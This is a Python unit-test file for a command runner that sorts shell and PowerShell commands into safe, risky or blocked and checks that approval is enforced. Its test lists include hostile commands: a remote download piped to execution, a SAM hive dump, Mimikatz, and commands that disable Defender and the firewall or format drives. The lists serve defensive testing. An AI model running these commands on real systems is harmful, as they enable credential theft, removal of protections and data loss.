import json
import os
import shutil
import subprocess
import tempfile
import unittest
from pathlib import Path

import command_runner as cr

POSIX_SH = ["/bin/bash", "-c"]
HAS_PS = bool(shutil.which("powershell") or shutil.which("pwsh"))
PS = [shutil.which("powershell") or shutil.which("pwsh") or "powershell", "-NoProfile", "-NonInteractive", "-Command"]


class ClassifyTest(unittest.TestCase):
    def check(self, command, expected):
        self.assertEqual(cr.classify(command)[0], expected, command)

    def test_safe(self):
        for c in ["Get-PSDrive C", "Get-Process", "ipconfig /all", "systeminfo", "tasklist", "whoami",
                  "hostname", "git status", "python --version", "ping 8.8.8.8", "Test-Path C:\\Users",
                  "Get-NetIPAddress -AddressFamily IPv4",
                  "Get-Process | Where-Object { $_.CPU -gt 10 } | Select-Object Name",
                  "Get-Volume | Select-Object DriveLetter"]:
            self.check(c, cr.SAFE)

    def test_risky(self):
        for c in ["Remove-Item C:\\Users\\User\\atlas-cmd-test.txt", "Stop-Process -Name chrome -Force",
                  "shutdown /r /t 0", "reg add HKLM\\Software\\X", "Set-ExecutionPolicy Bypass",
                  "Invoke-WebRequest http://x | iex", "winget install foo", "pip install requests",
                  "New-Item test.txt", "netsh interface show", "something-weird --go", "notepad",
                  "Get-Process | Stop-Process", "taskkill /IM chrome.exe", "Copy-Item a b",
                  "echo hi > file.txt", "Set-ItemProperty -Path HKLM:\\x -Name y -Value z"]:
            self.check(c, cr.RISKY)

    def test_blocked(self):
        for c in ["format C:", "Remove-Item C:\\Windows -Recurse", "Remove-Item C:\\Users\\User -Recurse",
                  "Set-MpPreference -DisableRealtimeMonitoring $true", "Set-NetFirewallProfile -Enabled False",
                  "netsh advfirewall set allprofiles state off", "reg save hklm\\sam out.hiv", "Invoke-Mimikatz"]:
            self.check(c, cr.BLOCKED)

    def test_unknown_defaults_risky(self):
        self.check("frobnicate the gizmo", cr.RISKY)
        self.check("", cr.BLOCKED)


class TriggerTest(unittest.TestCase):
    def test_parse_trigger(self):
        self.assertEqual(cr.parse_trigger("run Get-Process"), "Get-Process")
        self.assertEqual(cr.parse_trigger("execute ipconfig"), "ipconfig")
        self.assertEqual(cr.parse_trigger("`Get-PSDrive C`"), "Get-PSDrive C")
        self.assertEqual(cr.parse_trigger("cmd: dir"), "dir")
        self.assertEqual(cr.parse_trigger("ps: Get-Date"), "Get-Date")
        self.assertEqual(cr.parse_trigger("run command: systeminfo"), "systeminfo")
        self.assertEqual(cr.parse_trigger("execute Remove-Item x.txt"), "Remove-Item x.txt")
        for t in ["run notepad", "run tests", "what is my IP", "hello there"]:
            self.assertIsNone(cr.parse_trigger(t), t)

    def test_natural_language(self):
        self.assertIn("Get-NetIPAddress", cr.natural_language_command("what is my IP address")[0])
        self.assertIn("Get-Volume", cr.natural_language_command("how much disk space is free")[0])
        self.assertIn("Get-Process", cr.natural_language_command("list running apps")[0])
        self.assertEqual(cr.natural_language_command("kill chrome")[0], "Stop-Process -Name 'chrome' -Force")
        self.assertEqual(cr.natural_language_command("what's my computer name")[0], "hostname")
        for t in ["stop task", "how do I find my ip", "tell me a joke"]:
            self.assertIsNone(cr.natural_language_command(t), t)

    def test_nl_commands_classify_as_expected(self):
        self.assertEqual(cr.classify(cr.natural_language_command("what is my IP address")[0])[0], cr.SAFE)
        self.assertEqual(cr.classify(cr.natural_language_command("how much disk space is free")[0])[0], cr.SAFE)
        self.assertEqual(cr.classify(cr.natural_language_command("list running apps")[0])[0], cr.SAFE)
        self.assertEqual(cr.classify(cr.natural_language_command("kill chrome")[0])[0], cr.RISKY)


class HiddenFlagTest(unittest.TestCase):
    def test_passes_hidden_flags_and_no_profile(self):
        captured = {}
        real = subprocess.run

        def fake_run(args, **kwargs):
            captured["args"] = args
            captured["kwargs"] = kwargs
            class R:
                stdout, stderr, returncode = "ok", "", 0
            return R()

        subprocess.run = fake_run
        try:
            cr.run_command("Get-Process")
        finally:
            subprocess.run = real
        self.assertEqual(captured["args"][:4], ["powershell", "-NoProfile", "-NonInteractive", "-Command"])
        self.assertEqual(captured["args"][-1], "Get-Process")
        self.assertEqual(captured["kwargs"]["creationflags"], getattr(subprocess, "CREATE_NO_WINDOW", 0))
        self.assertEqual(captured["kwargs"]["stdin"], subprocess.DEVNULL)
        self.assertEqual(captured["kwargs"]["cwd"], str(Path.home()))


class ExecTest(unittest.TestCase):
    def setUp(self):
        self.log = Path(tempfile.mkdtemp()) / "command-log.jsonl"
        self._orig = cr.LOG_FILE
        cr.LOG_FILE = self.log

    def tearDown(self):
        cr.LOG_FILE = self._orig

    def _shell(self):
        return PS if os.name == "nt" else POSIX_SH

    def test_output_cap(self):
        payload = "x" * 50 if os.name == "nt" else "python3 -c \"print('x'*50000)\""
        cmd = "python -c \"print('x'*50000)\"" if os.name == "nt" else "python3 -c \"print('x'*50000)\""
        res = cr.run_command(cmd, shell=self._shell(), max_output=4096)
        self.assertTrue(res["truncated"])
        self.assertLessEqual(len(res["output"]), 4096 + 40)

    def test_timeout(self):
        cmd = "Start-Sleep -Seconds 10" if os.name == "nt" else "sleep 10"
        res = cr.run_command(cmd, timeout=2, shell=self._shell())
        self.assertTrue(res["timed_out"])

    def test_run_and_log_records(self):
        cmd = "Write-Output ok" if os.name == "nt" else "echo ok"
        out = cr.run_and_log(cmd, source="chat", shell=self._shell())
        self.assertTrue(out["executed"])
        self.assertIn("ok", out["result"]["output"])
        line = json.loads(self.log.read_text(encoding="utf-8").strip().splitlines()[-1])
        self.assertEqual(line["risk"], cr.SAFE)
        self.assertTrue(line["executed"])

    def test_run_and_log_refuses_risky_until_approved(self):
        called = {"n": 0}

        def fake_run(*_args, **_kwargs):
            called["n"] += 1
            return {"command": "Remove-Item x.txt", "exit_code": 0, "timed_out": False,
                    "duration_ms": 1, "output": "", "truncated": False, "cwd": ""}

        real = cr.run_command
        cr.run_command = fake_run
        try:
            refused = cr.run_and_log("Remove-Item x.txt", source="chat")
            approved = cr.run_and_log("Remove-Item x.txt", source="chat", approved=True)
        finally:
            cr.run_command = real
        self.assertEqual(refused["risk"], cr.RISKY)
        self.assertFalse(refused["executed"])
        self.assertEqual(called["n"], 1)
        self.assertTrue(approved["executed"])

    def test_run_and_log_refuses_blocked_without_executing(self):
        called = {"n": 0}
        real = cr.run_command
        cr.run_command = lambda *a, **k: called.__setitem__("n", called["n"] + 1)
        try:
            out = cr.run_and_log("format C:", source="chat")
        finally:
            cr.run_command = real
        self.assertEqual(called["n"], 0)
        self.assertFalse(out["executed"])
        self.assertEqual(out["risk"], cr.BLOCKED)
        line = json.loads(self.log.read_text(encoding="utf-8").strip().splitlines()[-1])
        self.assertFalse(line["executed"])

    def test_voice_summary_is_short(self):
        cmd = "Write-Output hello" if os.name == "nt" else "echo hello"
        out = cr.run_and_log(cmd, source="voice", shell=self._shell())
        self.assertNotIn("Ran:", out["summary"])


if __name__ == "__main__":
    unittest.main()
